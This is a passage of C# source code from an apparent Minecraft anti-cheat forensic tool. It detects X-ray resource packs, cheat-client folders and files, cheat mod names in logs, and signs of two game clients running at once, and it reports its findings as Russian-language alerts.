                            alerts.Add(MakeAlert("resourcepack", "high", "Скрытый код внутри ресурспака", "Внутри ZIP-ресурспака обнаружен файл: " + e.FullName, zipPath, File.GetLastWriteTime(zipPath)));
                        }
                        if (low == "pack.mcmeta")
                        {
                            using (Stream s = e.Open()) using (StreamReader sr = new StreamReader(s))
                            {
                                string txt = sr.ReadToEnd().ToLowerInvariant();
                                if (txt.Contains("xray") || txt.Contains("x-ray") || txt.Contains("ore finder") || txt.Contains("cave finder") || txt.Contains("fullbright"))
                                    packMetaXray = true;
                            }
                        }
                        // XRay packs typically override stone/deepslate/netherrack/dirt/gravel block models with empty/culled elements!
                        if ((low.EndsWith("models/block/stone.json") || low.EndsWith("models/block/deepslate.json") ||
                             low.EndsWith("models/block/netherrack.json") || low.EndsWith("models/block/dirt.json") ||
                             low.EndsWith("models/block/andesite.json") || low.EndsWith("models/block/diorite.json") ||
                             low.EndsWith("models/block/granite.json") || low.EndsWith("models/block/tuff.json")) && e.Length < 400)
                        {
                            using (Stream s = e.Open()) using (StreamReader sr = new StreamReader(s))
                            {
                                string txt = sr.ReadToEnd().Replace(" ", "").Replace("\r", "").Replace("\n", "");
                                if (txt == "{}" || txt.Contains("\"elements\":[]") || txt.Contains("xray"))
                                    xrayModelHits++;
                            }
                        }
                    }
                    if (packMetaXray || xrayModelHits >= 2)
                    {
                        alerts.Add(MakeAlert("resourcepack", "high", "Обнаружен XRay / Fullbright ресурспак",
                            string.Format("pack.mcmeta XRay={0}, прозрачных/пустых моделей камня/пород={1}.", packMetaXray, xrayModelHits),
                            zipPath, File.GetLastWriteTime(zipPath)));
                    }
                }
            }
            catch { }
        }

        private static void InspectResourcepackFolder(string dirPath, List<ForensicAlert> alerts)
        {
            try
            {
                string meta = Path.Combine(dirPath, "pack.mcmeta");
                if (File.Exists(meta))
                {
                    string txt = File.ReadAllText(meta).ToLowerInvariant();
                    if (txt.Contains("xray") || txt.Contains("x-ray") || txt.Contains("fullbright"))
                        alerts.Add(MakeAlert("resourcepack", "high", "Обнаружен XRay / Fullbright ресурспак (папка)", "В pack.mcmeta указан XRay/Fullbright.", dirPath, Directory.GetLastWriteTime(dirPath)));
                }
                string blockDir = Path.Combine(dirPath, "assets\\minecraft\\models\\block");
                if (Directory.Exists(blockDir))
                {
                    int hits = 0;
                    foreach (string b in new string[] { "stone.json", "deepslate.json", "netherrack.json", "dirt.json" })
                    {
                        string bp = Path.Combine(blockDir, b);
                        if (File.Exists(bp) && new FileInfo(bp).Length < 400)
                        {
                            string t = File.ReadAllText(bp).Replace(" ", "").Replace("\r", "").Replace("\n", "");
                            if (t == "{}" || t.Contains("\"elements\":[]")) hits++;
                        }
                    }
                    if (hits >= 2)
                        alerts.Add(MakeAlert("resourcepack", "high", "Обнаружен XRay ресурспак (подмена моделей блоков)", "Пустые модели для камня/пород (" + hits + " шт.).", dirPath, Directory.GetLastWriteTime(dirPath)));
                }
            }
            catch { }
        }

        // 2. Scan Cheat Config Folders & Known Cheat Client Directories
        public static void ScanCheatConfigs(List<string> gameDirs, List<ForensicAlert> alerts)
        {
            List<string> roots = new List<string>();
            roots.Add(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData));
            roots.Add(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData));
            roots.Add(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile));
            roots.Add("C:\\");
            foreach (string gd in gameDirs)
            {
                roots.Add(gd);
                roots.Add(Path.Combine(gd, "config"));
                roots.Add(Path.Combine(gd, "versions"));
            }

            HashSet<string> checkedRoots = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            HashSet<string> seenAlerts = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            foreach (string root in roots)
            {
                if (string.IsNullOrEmpty(root) || !Directory.Exists(root) || !checkedRoots.Add(Path.GetFullPath(root))) continue;
                try
                {
                    foreach (string dir in Directory.GetDirectories(root))
                    {
                        string name = Path.GetFileName(dir);
                        SigDef sig = MatchDiskSignature(name);
                        if (sig != null && seenAlerts.Add(dir))
                        {
                            alerts.Add(MakeAlert("config", sig.Severity, "Папка конфига/чита: " + sig.Label, "Обнаружена директория с именем чита/модуля.", dir, Directory.GetLastWriteTime(dir)));
                        }
                    }
                    foreach (string file in Directory.GetFiles(root))
                    {
                        string name = Path.GetFileName(file);
                        SigDef sig = MatchDiskSignature(name);
                        if (sig != null && seenAlerts.Add(file))
                        {
                            alerts.Add(MakeAlert("config", sig.Severity, "Файл конфига/чита: " + sig.Label, "Обнаружен файл с сигнатурой чита.", file, File.GetLastWriteTime(file)));
                        }
                    }
                }
                catch { }
            }
        }

        // 3. Scan Minecraft Logs + Dual-Minecraft ("Двойной майн") Session Overlap & Proxy Detector
        private class LogSessionInfo
        {
            public string FilePath;
            public string GameDir;
            public bool IsLatest;
            public DateTime StartTs;
            public DateTime EndTs;
            public DateTime LastWriteTime;
            public bool HasServerConnect;
            public bool ConnectedToLocalhost;
            public string LocalhostLine;
            public int LaunchMarkerCount;
            public int UserSetCount;
            public int BackwardTimeJumps;
            public bool HasLockError;
        }

        private static readonly Regex LogTimeRx = new Regex("^\\[(\\d{2}):(\\d{2}):(\\d{2})\\]", RegexOptions.Compiled);

        private static bool TryParseLogSession(string text, string logPath, string gameDir, DateTime lastWrite, bool isLatest, out LogSessionInfo info)
        {
            info = new LogSessionInfo();
            info.FilePath = logPath;
            info.GameDir = gameDir;
            info.IsLatest = isLatest;
            info.LastWriteTime = lastWrite;
            if (string.IsNullOrEmpty(text)) return false;

            string[] lines = text.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries);
            TimeSpan firstTod = TimeSpan.MinValue;
            TimeSpan lastTod = TimeSpan.MinValue;
            TimeSpan prevTod = TimeSpan.MinValue;
            int maxScan = Math.Min(lines.Length, 15000);

            for (int i = 0; i < maxScan; i++)
            {
                string line = lines[i];
                Match m = LogTimeRx.Match(line);
                if (m.Success)
                {
                    int hh = int.Parse(m.Groups[1].Value), mm = int.Parse(m.Groups[2].Value), ss = int.Parse(m.Groups[3].Value);
                    if (hh < 24 && mm < 60 && ss < 60)
                    {
                        TimeSpan cur = new TimeSpan(hh, mm, ss);
                        if (firstTod == TimeSpan.MinValue) firstTod = cur;
                        if (prevTod != TimeSpan.MinValue && cur < prevTod)
                        {
                            double backSec = (prevTod - cur).TotalSeconds;
                            // Ignore midnight rollover (23:5x -> 00:0x); flag real interleaved dual-instance backward jumps (15s .. 6h)!
                            if (backSec >= 15 && backSec <= 21600) info.BackwardTimeJumps++;
                        }
                        prevTod = cur;
                    }
                }
                if (line.IndexOf("Setting user:", StringComparison.OrdinalIgnoreCase) >= 0) info.UserSetCount++;
                if (line.IndexOf("Loading Minecraft ", StringComparison.OrdinalIgnoreCase) >= 0 ||
                    line.IndexOf("Backend library: LWJGL", StringComparison.OrdinalIgnoreCase) >= 0) info.LaunchMarkerCount++;
                if ((line.IndexOf("Unable to move file", StringComparison.OrdinalIgnoreCase) >= 0 ||
                     line.IndexOf("Unable to delete file", StringComparison.OrdinalIgnoreCase) >= 0 ||
                     line.IndexOf("used by another process", StringComparison.OrdinalIgnoreCase) >= 0) &&
                    line.IndexOf("latest.log", StringComparison.OrdinalIgnoreCase) >= 0) info.HasLockError = true;

                if (line.IndexOf("Connecting to ", StringComparison.OrdinalIgnoreCase) >= 0)
                {
                    info.HasServerConnect = true;
                    string low = line.ToLowerInvariant();
                    if (low.Contains("connecting to 127.0.0.1") || low.Contains("connecting to localhost") || low.Contains("connecting to [::1]"))
                    {
                        info.ConnectedToLocalhost = true;
                        info.LocalhostLine = Truncate(line, 180);
                    }
                }
            }
            for (int i = lines.Length - 1; i >= Math.Max(0, lines.Length - 400); i--)
            {
                Match m = LogTimeRx.Match(lines[i]);
                if (m.Success)
                {
                    int hh = int.Parse(m.Groups[1].Value), mm = int.Parse(m.Groups[2].Value), ss = int.Parse(m.Groups[3].Value);
                    if (hh < 24 && mm < 60 && ss < 60) { lastTod = new TimeSpan(hh, mm, ss); break; }
                }
            }
            if (firstTod == TimeSpan.MinValue || lastTod == TimeSpan.MinValue) return false;

            DateTime anchorDate = lastWrite.Date;
            DateTime endDt = anchorDate.Add(lastTod);
            if ((endDt - lastWrite).TotalHours > 12) endDt = endDt.AddDays(-1);
            DateTime startDt = endDt.Date.Add(firstTod);
            if (startDt > endDt.AddMinutes(5)) startDt = startDt.AddDays(-1);

            info.StartTs = startDt;
            info.EndTs = endDt;
            return true;
        }

        public static void ScanDualMinecraftAndLogs(List<string> gameDirs, List<ProcessScanResult> liveProcs, HashSet<string> currentModNames, List<ForensicAlert> alerts, List<ForensicAlert> antiSsAlerts, List<TimelineEvent> timeline)
        {
            List<DateTime> runningStarts = ExtractMcStartTimes(liveProcs);
            List<LogSessionInfo> recentSessions = new List<LogSessionInfo>();
            HashSet<string> scannedLogs = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            foreach (string gd in gameDirs)
            {
                string logDir = Path.Combine(gd, "logs");
                if (!Directory.Exists(logDir) || !scannedLogs.Add(Path.GetFullPath(logDir))) continue;

                try
                {
                    string latest = Path.Combine(logDir, "latest.log");
                    if (File.Exists(latest))
                    {
                        FileInfo fi = new FileInfo(latest);
                        if (fi.Length == 0)
                            alerts.Add(MakeAlert("logs", "medium", "Пустой latest.log", "Файл логов пуст — возможно был очищен перед проверкой.", latest, fi.LastWriteTime));
                        else
                        {
                            string txt = ReadSharedText(latest);
                            AnalyzeLogText(txt, latest, fi.LastWriteTime, true, currentModNames, alerts);
                            LogSessionInfo si;
                            if ((DateTime.Now - fi.LastWriteTime).TotalHours <= 24 && TryParseLogSession(txt, latest, gd, fi.LastWriteTime, true, out si))
                            {
                                recentSessions.Add(si);
                                if (si.ConnectedToLocalhost)
                                    antiSsAlerts.Add(MakeAlert("dualmc", "high", "[Прокси/Синхронизация] Подключение Minecraft к 127.0.0.1 / localhost!", si.LocalhostLine, latest, fi.LastWriteTime));
                                if (si.UserSetCount >= 2 || si.LaunchMarkerCount >= 3)
                                {
                                    antiSsAlerts.Add(MakeAlert("dualmc", "high",
                                        string.Format("[Двойной майн] В одном latest.log зафиксировано {0} запуска Minecraft одновременно!", Math.Max(si.UserSetCount, 2)),
                                        "Два окна Minecraft стартовали из одной папки и писали в один заблокированный latest.log (метод «Выбор чистого клиента» / SystemDLC)!",
                                        latest, fi.LastWriteTime));
                                    AddTimeline(timeline, fi.LastWriteTime, "DualMC", "2 запуска в одном latest.log", latest, "high");
                                }
                                if (si.HasLockError)
                                {
                                    antiSsAlerts.Add(MakeAlert("dualmc", "high",
                                        "[Двойной майн] Конфликт блокировки latest.log (Log4j lock error)!",
                                        "Второй клиент Minecraft не смог ротировать latest.log, потому что первый клиент уже держал файл открытым!",
                                        latest, fi.LastWriteTime));
                                }
                                if (si.BackwardTimeJumps >= 2)
                                {
                                    antiSsAlerts.Add(MakeAlert("dualmc", "high",
                                        string.Format("[Двойной майн] Перемешанные таймстампы в latest.log ({0} откатов времени)!", si.BackwardTimeJumps),
                                        "Два процесса Minecraft одновременно писали строки в один файл latest.log!",
                                        latest, fi.LastWriteTime));
                                }
                            }
                        }
                    }

                    // Scan up to 8 most recent .log.gz archives from last 72h
                    List<FileInfo> gzFiles = new List<FileInfo>();
                    foreach (string gz in Directory.GetFiles(logDir, "*.log.gz"))
                    {
                        FileInfo fi = new FileInfo(gz);
                        if ((DateTime.Now - fi.LastWriteTime).TotalHours <= 72) gzFiles.Add(fi);
                    }
                    gzFiles.Sort(delegate(FileInfo a, FileInfo b) { return b.LastWriteTime.CompareTo(a.LastWriteTime); });
                    for (int i = 0; i < Math.Min(8, gzFiles.Count); i++)
                    {
                        try
                        {
                            using (FileStream fs = new FileStream(gzFiles[i].FullName, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
                            using (GZipStream gzs = new GZipStream(fs, CompressionMode.Decompress))
                            using (StreamReader sr = new StreamReader(gzs, Encoding.UTF8, true))
                            {
                                string txt = sr.ReadToEnd();
                                AnalyzeLogText(txt, gzFiles[i].FullName, gzFiles[i].LastWriteTime, false, currentModNames, alerts);
                                LogSessionInfo si;
                                if ((DateTime.Now - gzFiles[i].LastWriteTime).TotalHours <= 24 && TryParseLogSession(txt, gzFiles[i].FullName, gd, gzFiles[i].LastWriteTime, false, out si))
                                {
                                    recentSessions.Add(si);
                                    if (si.ConnectedToLocalhost && (DateTime.Now - gzFiles[i].LastWriteTime).TotalHours <= 6)
                                        antiSsAlerts.Add(MakeAlert("dualmc", "high", "[Прокси/Синхронизация] Недавнее подключение к 127.0.0.1 в архиве лога!", si.LocalhostLine, gzFiles[i].FullName, gzFiles[i].LastWriteTime));
                                    if ((si.UserSetCount >= 2 || si.HasLockError || si.BackwardTimeJumps >= 3) && (DateTime.Now - gzFiles[i].LastWriteTime).TotalHours <= 6)
                                        antiSsAlerts.Add(MakeAlert("dualmc", "high", "[Двойной майн] Следы 2 одновременных клиентов в архиве " + gzFiles[i].Name + "!",
                                            string.Format("Setting user×{0}, lockError={1}, откаты времени={2}.", si.UserSetCount, si.HasLockError, si.BackwardTimeJumps),
                                            gzFiles[i].FullName, gzFiles[i].LastWriteTime));
                                }
                            }
                        }
                        catch { }
                    }
                }
                catch { }
            }

            // Dual-Minecraft Detector 1: .log.gz archive created AFTER the currently running Minecraft launched!
            HashSet<string> flaggedDual = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            if (liveProcs != null)
            {
                foreach (ProcessScanResult lp in liveProcs)
                {
                    DateTime mcStart;
                    if (string.IsNullOrEmpty(lp.StartTime) || !DateTime.TryParse(lp.StartTime, out mcStart)) continue;
                    string lpGd = string.IsNullOrEmpty(lp.DetectedGameDir) ? "" : Path.GetFullPath(lp.DetectedGameDir);

                    foreach (LogSessionInfo si in recentSessions)
                    {
                        bool sameGd = !string.IsNullOrEmpty(lpGd) && string.Equals(Path.GetFullPath(si.GameDir), lpGd, StringComparison.OrdinalIgnoreCase);
                        bool nearMidnight = si.LastWriteTime.Hour == 0 && si.LastWriteTime.Minute <= 3;

                        if (!si.IsLatest && sameGd && !nearMidnight && si.LastWriteTime > mcStart.AddSeconds(45))
                        {
                            if (flaggedDual.Add("gz_after|" + si.FilePath))
                            {
                                string msg = string.Format("Текущий Minecraft (PID {0}) запущен в {1}, но архив {2} создан ПОЗЖЕ ({3}) — запускался и закрывался второй клиент!",
                                    lp.Pid, mcStart.ToString("HH:mm:ss"), Path.GetFileName(si.FilePath), si.LastWriteTime.ToString("HH:mm:ss"));
                                antiSsAlerts.Add(MakeAlert("dualmc", "high", "[Двойной майн] Архив .log.gz создан ПОСЛЕ старта текущего Minecraft!", msg, si.FilePath, si.LastWriteTime));
                                AddTimeline(timeline, si.LastWriteTime, "DualMC", "Ротация .log.gz при открытом MC", Path.GetFileName(si.FilePath), "high");
                            }
                        }

                        if (!si.IsLatest && (DateTime.Now - si.EndTs).TotalMinutes <= 20 && si.EndTs > mcStart.AddSeconds(30))
                        {
                            if (flaggedDual.Add("closed_while_open|" + si.FilePath))
                            {
                                string msg = string.Format("Вторая сессия ({0}, {1}–{2}) закрылась пока текущий Minecraft (PID {3}, старт {4}) уже работал!",
                                    Path.GetFileName(si.FilePath), si.StartTs.ToString("HH:mm:ss"), si.EndTs.ToString("HH:mm:ss"), lp.Pid, mcStart.ToString("HH:mm:ss"));
                                antiSsAlerts.Add(MakeAlert("dualmc", "high", "[Двойной майн] Закрыта вторая сессия Minecraft при открытом текущем клиенте!", msg, si.FilePath, si.EndTs));
                                AddTimeline(timeline, si.EndTs, "DualMC", "Закрыт 2-й клиент MC", Path.GetFileName(si.FilePath), "high");
                            }
                        }

                        if (si.IsLatest && sameGd && si.StartTs > mcStart.AddMinutes(2))
                        {
                            if (flaggedDual.Add("latest_later|" + si.FilePath))
                            {
                                string msg = string.Format("Текущий javaw.exe (PID {0}) стартовал в {1}, а latest.log начался позже ({2}) — признак перезаписи вторым клиентом!",
                                    lp.Pid, mcStart.ToString("HH:mm:ss"), si.StartTs.ToString("HH:mm:ss"));
                                antiSsAlerts.Add(MakeAlert("dualmc", "high", "[Двойной майн] latest.log начался позже запуска текущего javaw.exe!", msg, si.FilePath, si.StartTs));
                            }
                        }

                        if (si.IsLatest && sameGd && !si.HasServerConnect && (DateTime.Now - mcStart).TotalMinutes >= 3)
                        {
                            // Check if ANOTHER session recently connected to a server within last 15 min!
                            foreach (LogSessionInfo other in recentSessions)
                            {
                                if (other == si || !other.HasServerConnect) continue;
                                if ((DateTime.Now - other.EndTs).TotalMinutes <= 15 && flaggedDual.Add("decoy|" + lp.Pid))
                                {
                                    string msg = string.Format("Текущий клиент (PID {0}, запущен {1}) ни разу не подключался к серверу, а другая сессия ({2}) играла в {3}!",
                                        lp.Pid, mcStart.ToString("HH:mm:ss"), Path.GetFileName(other.FilePath), other.EndTs.ToString("HH:mm:ss"));
                                    antiSsAlerts.Add(MakeAlert("dualmc", "high", "[Подмена клиента] Текущий Minecraft пустой, но другая сессия только что играла!", msg, other.FilePath, other.EndTs));
                                    break;
                                }
                            }
                        }
                    }
                }
            }

            // Dual-Minecraft Detector 2: Overlapping log session time ranges (same OR different gameDirs!)
            for (int i = 0; i < recentSessions.Count; i++)
            {
                LogSessionInfo a = recentSessions[i];
                if (a.EndTs <= a.StartTs.AddSeconds(15)) continue;
                for (int j = i + 1; j < recentSessions.Count; j++)
                {
                    LogSessionInfo b = recentSessions[j];
                    if (b.EndTs <= b.StartTs.AddSeconds(15)) continue;
                    DateTime ovStart = a.StartTs > b.StartTs ? a.StartTs : b.StartTs;
                    DateTime ovEnd = a.EndTs < b.EndTs ? a.EndTs : b.EndTs;
                    if ((ovEnd - ovStart).TotalSeconds >= 35)
                    {
                        if (flaggedDual.Add("overlap|" + i + "|" + j) && flaggedDual.Count < 10)
                        {
                            string msg = string.Format("Сессия 1 ({0} {1}–{2}) пересекается с Сессией 2 ({3} {4}–{5}) на {6:F0}с — одновременно работали два клиента!",
                                Path.GetFileName(a.FilePath), a.StartTs.ToString("HH:mm:ss"), a.EndTs.ToString("HH:mm:ss"),
                                Path.GetFileName(b.FilePath), b.StartTs.ToString("HH:mm:ss"), b.EndTs.ToString("HH:mm:ss"),
                                (ovEnd - ovStart).TotalSeconds);
                            antiSsAlerts.Add(MakeAlert("dualmc", "high", "[Двойной майн] Пересекающиеся по времени сессии Minecraft в логах!", msg, a.FilePath + " | " + b.FilePath, ovEnd));
                            AddTimeline(timeline, ovEnd, "DualMC", "Одновременная работа 2 сессий MC", Path.GetFileName(a.FilePath) + " + " + Path.GetFileName(b.FilePath), "high");
                        }
                    }
                }
            }
        }

        private static string ReadSharedText(string path)
        {
            using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
            using (StreamReader sr = new StreamReader(fs, Encoding.UTF8, true))
            {
                return sr.ReadToEnd();
            }
        }

        private static List<DateTime> ExtractMcStartTimes(List<ProcessScanResult> liveProcs)
        {
            List<DateTime> res = new List<DateTime>();
            if (liveProcs == null) return res;
            foreach (ProcessScanResult lp in liveProcs)
            {
                DateTime dt;
                if (!string.IsNullOrEmpty(lp.StartTime) && DateTime.TryParse(lp.StartTime, out dt)) res.Add(dt);
            }
            return res;
        }

        private static bool IsNearAnyMcStart(DateTime ts, List<DateTime> mcStarts, int windowMinutes)
        {
            if (ts <= DateTime.MinValue || mcStarts == null || mcStarts.Count == 0) return false;
            foreach (DateTime s in mcStarts)
            {
                if (Math.Abs((ts - s).TotalMinutes) <= windowMinutes || (ts >= s && ts <= DateTime.Now.AddMinutes(2)))
                    return true;
            }
            return false;
        }

        public static void ScanMinecraftLogs(List<string> gameDirs, HashSet<string> currentModNames, List<ForensicAlert> alerts)
        {
            ScanDualMinecraftAndLogs(gameDirs, null, currentModNames, alerts, alerts, null);
        }

        private static readonly Regex LogSettingUserRx = new Regex("Setting user:\\s*([A-Za-z0-9_]{3,24})", RegexOptions.IgnoreCase | RegexOptions.Compiled);
        private static readonly Regex LogPlayerContextRx = new Regex(
            "(?:\\[CHAT\\]|\\[System\\]|chat\\.type\\.|ChatHud|Setting user:|GameProfile|authlib|Yggdrasil|textures\\.minecraft\\.net|" +
            "SkinManager|PlayerSkin|PlayerList|PlayerInfo|unknown player|unknown team|Scoreboard|Objective|ClientPlayNetworkHandler|" +
            "Received passengers|joined the game|left the game|присоединился|покинул|was slain|was killed|fell from|" +
            "advancement|достижение|выполнил испытание|minecraft:no_knockback|damage_type/no_knockback|preliminary|" +
            "SoundEngine|Missing sound|Missing texture|Unable to resolve texture|Couldn't load tag|Ignoring player info|" +
            "Fetching profile|Profile lookup|uuid=|name='|name=\"|<[A-Za-z0-9_]{3,20}>)",
            RegexOptions.IgnoreCase | RegexOptions.Compiled);

        private static bool IsStrongModLoaderLogLine(string low)
        {
            return low.Contains("loading ") || low.Contains("mods [") || low.Contains("fabricloader") ||
                   low.Contains("mixin") || low.Contains(".jar") || low.Contains(".class") ||
                   low.Contains("at ru.") || low.Contains("at wtf.") || low.Contains("at im.") ||
                   low.Contains("at dev.") || low.Contains("at com.") || low.Contains("at net.") ||
                   low.Contains("mod '") || low.Contains("baritone") || low.Contains("accesswidener") ||
                   low.Contains("refmap") || low.Contains("clickgui") || low.Contains("modulemanager");
        }

        private static bool LooksLikePlayerNickMatch(string lowLine, string pat)
        {
            int idx = lowLine.IndexOf(pat, StringComparison.Ordinal);
            if (idx < 0) return false;
            int end = idx + pat.Length;
            // Inside a longer Minecraft nickname like mhub_nebust or x_cortexclient_x
            if (idx > 0 && (char.IsLetterOrDigit(lowLine[idx - 1]) || lowLine[idx - 1] == '_')) return true;
            if (end < lowLine.Length && (char.IsLetterOrDigit(lowLine[end]) || lowLine[end] == '_')) return true;
            // Surrounded by chat/nick delimiters or followed by gameplay verbs
            if (idx > 0 && (lowLine[idx - 1] == '<' || lowLine[idx - 1] == '@')) return true;
            string after = (end < lowLine.Length) ? lowLine.Substring(end, Math.Min(24, lowLine.Length - end)) : "";
            string before = lowLine.Substring(Math.Max(0, idx - 24), idx - Math.Max(0, idx - 24));
            if (after.StartsWith(">") || after.StartsWith(":") || after.StartsWith(" joined") || after.StartsWith(" left") ||
                after.StartsWith(" was ") || after.StartsWith(" has ") || after.StartsWith(" died") || after.StartsWith(" killed") ||
                after.StartsWith(" вош") || after.StartsWith(" выш") || after.StartsWith(" убил") || after.StartsWith(" погиб") ||
                after.StartsWith("'s "))
                return true;
            if (before.EndsWith("player ") || before.EndsWith("user ") || before.EndsWith("user: ") || before.EndsWith("nick ") ||
                before.EndsWith("profile ") || before.EndsWith("team ") || before.EndsWith("for ") || before.EndsWith("by ") ||
                before.EndsWith("игрок ") || before.EndsWith("игрока ") || before.EndsWith("игроком "))
                return true;
            return false;
        }

        private static void AnalyzeLogText(string text, string logPath, DateTime ts, bool isLatest, HashSet<string> currentModNames, List<ForensicAlert> alerts)
        {
            if (string.IsNullOrEmpty(text)) return;
            HashSet<string> matchedInLog = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            HashSet<string> logUsernames = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            string[] lines = text.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries);
            int maxLines = Math.Min(lines.Length, 15000);

            for (int i = 0; i < Math.Min(lines.Length, 3000); i++)
            {
                Match mu = LogSettingUserRx.Match(lines[i]);
                if (mu.Success) logUsernames.Add(mu.Groups[1].Value.ToLowerInvariant());
            }

            bool inModList = false;
            for (int i = 0; i < maxLines; i++)
            {
                string line = lines[i];
                if (line.IndexOf("Loading ", StringComparison.OrdinalIgnoreCase) >= 0 && line.IndexOf(" mods:", StringComparison.OrdinalIgnoreCase) >= 0)
                {
                    inModList = true;
                    continue;
                }
                if (inModList)
                {
                    if (line.StartsWith("\t") || line.StartsWith("  -") || line.StartsWith("    ")) { /* still in Fabric mod list */ }
                    else inModList = false;
                }

                // Skip player chat, profiles, skins, scoreboards, joins/deaths & vanilla Minecraft warnings!
                if (LogPlayerContextRx.IsMatch(line)) continue;

                // Detect Fabric/Forge loaded mods & suspicious obfuscated mixin warnings
                if (line.Contains("Mixin") && (line.Contains("net.a.a.") || line.Contains(".a$")))
                {
                    if (matchedInLog.Add("obf_mixin"))
                        alerts.Add(MakeAlert("logs", "high", "Обфусцированный Mixin в логе игры", Truncate(line, 180), logPath, ts));
                }

                string lowLine = line.ToLowerInvariant();
                bool strongCodeLine = inModList || IsStrongModLoaderLogLine(lowLine);
                SigDef sig = MatchDiskSignature(line);
                if (sig == null && strongCodeLine && lowLine.Contains("."))
                    sig = MatchDiskSignature(lowLine.Replace('.', '/'));
                if (sig != null && (sig.Severity == "high" || sig.Group == "client" || sig.Group == "combat"))
                {
                    // Never flag if the match is the player's own username or looks like a player nickname in gameplay logs!
                    bool isOwnNick = false;
                    foreach (string u in logUsernames)
                    {
                        if (u == sig.Pattern || u.Contains(sig.Pattern)) { isOwnNick = true; break; }
                    }
                    if (isOwnNick && !strongCodeLine) continue;
                    if (!strongCodeLine && LooksLikePlayerNickMatch(lowLine, sig.Pattern)) continue;
                    // Only accept client/module names from logs if they appear in real mod-loader / mixin / stacktrace / jar context
                    if (!strongCodeLine && !lowLine.Contains("error") && !lowLine.Contains("exception") && !lowLine.Contains("warn")) continue;

                    if (matchedInLog.Add(sig.Pattern) && matchedInLog.Count <= 20)
                    {
                        string logSev = (strongCodeLine && sig.Group == "client") ? sig.Severity : "medium";
                        ForensicAlert logAl = MakeAlert("logs", logSev,
                            (isLatest ? "latest.log · " : "архив лога · ") + sig.Label,
                            Truncate(line, 200), logPath, ts);
                        int cFrom = Math.Max(0, i - 12);
                        int cTo = Math.Min(lines.Length - 1, i + 12);
                        for (int ci = cFrom; ci <= cTo; ci++)
                            logAl.ContextLines.Add(string.Format("{0} {1,5} │ {2}", ci == i ? ">>" : "  ", ci + 1, Truncate(lines[ci], 260)));
                        alerts.Add(logAl);
                    }
                }
            }
        }

        [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern uint QueryDosDevice(string lpDeviceName, StringBuilder lpTargetPath, uint ucchMax);

        private static Dictionary<string, string> BuildDeviceToDriveMap()
        {
            Dictionary<string, string> map = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
            for (char c = 'A'; c <= 'Z'; c++)
            {
                string drv = c + ":";
                StringBuilder sb = new StringBuilder(512);
                if (QueryDosDevice(drv, sb, 512) > 0)
                {
                    string dev = sb.ToString();
                    if (!string.IsNullOrEmpty(dev) && !map.ContainsKey(dev)) map[dev] = drv;
                }
            }
            return map;
        }

        private static string ConvertDevicePath(string raw, Dictionary<string, string> devMap)
        {
            if (string.IsNullOrEmpty(raw)) return raw;
            foreach (KeyValuePair<string, string> kv in devMap)
            {
                if (raw.StartsWith(kv.Key + "\\", StringComparison.OrdinalIgnoreCase))
                    return kv.Value + raw.Substring(kv.Key.Length);
            }
            return raw;
        }

        private static bool IsDriveMounted(string path)
        {
            if (string.IsNullOrEmpty(path) || path.Length < 2 || path[1] != ':') return true;
            try { return Directory.Exists(path.Substring(0, 2) + "\\"); } catch { return true; }
        }

        private static void AddTimeline(List<TimelineEvent> tl, DateTime ts, string src, string action, string target, string sev)
        {
            if (tl == null || ts <= DateTime.MinValue || ts.Year < 2015) return;
            TimelineEvent ev = new TimelineEvent();
            ev.Timestamp = ts.ToString("yyyy-MM-dd HH:mm:ss");
            ev.Source = src;
            ev.Action = action;
            ev.Target = target;
            ev.Severity = sev;
            tl.Add(ev);
        }

        [DllImport("ntdll.dll")]
        private static extern uint RtlGetCompressionWorkSpaceSize(ushort compressionFormatAndEngine, out uint compressBufferWorkSpaceSize, out uint compressFragmentWorkSpaceSize);

        [DllImport("ntdll.dll")]
        private static extern uint RtlDecompressBufferEx(ushort compressionFormat, byte[] uncompressedBuffer, uint uncompressedBufferSize, byte[] compressedBuffer, uint compressedBufferSize, out uint finalUncompressedSize, IntPtr workSpace);

        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool OpenClipboard(IntPtr hWndNewOwner);

        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool CloseClipboard();

        [DllImport("user32.dll", SetLastError = true)]
        private static extern IntPtr GetClipboardData(uint uFormat);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GlobalLock(IntPtr hMem);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool GlobalUnlock(IntPtr hMem);

        private static string ReadClipboardTextReadOnly()
        {
            string result = "";
            Thread t = new Thread(delegate()
            {
                try
                {
                    if (!OpenClipboard(IntPtr.Zero)) return;
                    try
                    {
                        IntPtr hData = GetClipboardData(13); // CF_UNICODETEXT
                        if (hData != IntPtr.Zero)
                        {
                            IntPtr ptr = GlobalLock(hData);
                            if (ptr != IntPtr.Zero)
                            {
                                try { result = Marshal.PtrToStringUni(ptr) ?? ""; }
                                finally { GlobalUnlock(hData); }
                            }
                        }
                    }
                    finally { CloseClipboard(); }
                }
                catch { }
            });
            t.SetApartmentState(ApartmentState.STA);
            t.Start();
            t.Join(400);
            return result;
        }

        // 4. Full Windows Forensics Suite: BAM/DAM, PcaSvc, ShimCache, Elevation, ShellBags, UserAssist, MuiCache, Prefetch (MAM), Python/IDLE, Recent, $Recycle.Bin, USB, Browsers, Alts
        public static void ScanWindowsForensics(bool isAdmin, List<string> gameDirs, FullSsReport report)
        {
            List<ForensicAlert> alerts = report.WindowsTraceAlerts;
            List<TimelineEvent> timeline = report.Timeline;
            List<DateTime> mcStarts = ExtractMcStartTimes(report.LiveProcesses);

            ScanBamAndDam(mcStarts, alerts, timeline);
            ScanPcaSvc(mcStarts, alerts, timeline);
